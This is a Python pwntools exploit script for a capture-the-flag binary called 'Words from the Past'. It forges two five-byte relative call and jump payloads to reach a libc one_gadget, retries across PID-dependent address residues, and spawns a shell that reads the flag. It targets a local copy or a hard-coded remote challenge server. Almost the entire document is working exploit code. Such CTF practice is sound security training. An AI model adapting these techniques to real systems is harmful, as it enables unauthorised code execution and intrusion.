#!/usr/bin/env python3
"""Two-stage five-byte exploit for Cyber Apocalypse: Words from the Past."""

import argparse
import time

from pwn import context, p32, process, remote


TARGET_DIR = "/home/kaizo/challenges/pwn/cyber-apocalypse-ctf/words_from_the_past"
BINARY = f"{TARGET_DIR}/words_from_the_past"
LOADER = f"{TARGET_DIR}/glibc/ld-linux-x86-64.so.2"
LIBC_DIR = f"{TARGET_DIR}/glibc"
HOST = "154.57.164.72"
PORT = 32356

ONE_GADGET = 0x583F3
MAIN_OFFSET = 0x16D5
FIRST_MAPPING_OFFSET = 0x11000
FORBIDDEN = {0x00, 0x0A, 0xCC}
SYNC = b"fast and lethal..\n"


def stage1_payload():
    """E8 rel32 from PIE+0x11000 back to main."""
    rel32 = MAIN_OFFSET - FIRST_MAPPING_OFFSET - 5
    payload = b"\xE8" + p32(rel32, sign="signed")
    validate(payload, 0xE8)
    return payload


def stage2_payload(residue):
    """E9 rel32 from the PID-selected mapping to libc+ONE_GADGET."""
    if not 0 <= residue < 8:
        raise ValueError("PID residue must be in range(8)")
    distance_below_libc = (0x1000 + residue) << 12
    rel32 = ONE_GADGET + distance_below_libc - 5
    payload = b"\xE9" + p32(rel32)
    validate(payload, 0xE9)
    return payload


def validate(payload, opcode):
    assert len(payload) == 5
    assert payload[0] == opcode
    bad = [(index, byte) for index, byte in enumerate(payload) if byte in FORBIDDEN]
    if bad:
        raise ValueError(f"payload contains forbidden bytes: {bad}")


def connect(use_remote):
    if use_remote:
        return remote(HOST, PORT)
    return process([BINARY], cwd=TARGET_DIR)


def attempt(use_remote, residue, command):
    io = connect(use_remote)
    try:
        io.recvuntil(SYNC, timeout=5)
        io.send(stage1_payload())
        io.recvuntil(SYNC, timeout=5)
        io.send(stage2_payload(residue))
        time.sleep(0.15)
        io.sendline(command)
        output = io.recvrepeat(1.5)
        return output
    finally:
        io.close()


def main():
    parser = argparse.ArgumentParser()
    parser.add_argument("mode", nargs="?", choices=("local", "remote"), default="local")
    parser.add_argument(
        "--command",
        default=None,
        help="command sent to the spawned shell",
    )
    parser.add_argument("--rounds", type=int, default=4)
    parser.add_argument(
        "--residue",
        type=int,
        choices=range(8),
        default=None,
        help="hold one Stage 2 PID residue constant across retries",
    )
    args = parser.parse_args()

    use_remote = args.mode == "remote"
    print(f"mode={args.mode} use_remote={use_remote}")
    if args.command:
        command = args.command.encode()
    elif use_remote:
        command = b"cat flag* 2>/dev/null; cat /flag* 2>/dev/null"
    else:
        command = b"echo WORDS_FROM_THE_PAST_PWNED"

    print(f"stage1={stage1_payload().hex()}")
    for residue in range(8):
        print(f"stage2[{residue}]={stage2_payload(residue).hex()}")

    success_markers = (b"WORDS_FROM_THE_PAST_PWNED", b"HTB{")
    residue_order = [args.residue] if args.residue is not None else list(range(8))
    for round_number in range(args.rounds):
        for residue in residue_order:
            print(f"[*] round={round_number} residue={residue}")
            try:
                output = attempt(use_remote, residue, command)
            except (EOFError, TimeoutError, OSError) as error:
                print(f"[-] {type(error).__name__}: {error}")
                continue
            if output:
                print(output.decode(errors="replace"))
            if any(marker in output for marker in success_markers):
                print(f"[+] success with residue {residue}")
                return
    raise SystemExit("No successful PID residue observed")


if __name__ == "__main__":
    context.arch = "amd64"
    context.log_level = "error"
    main()
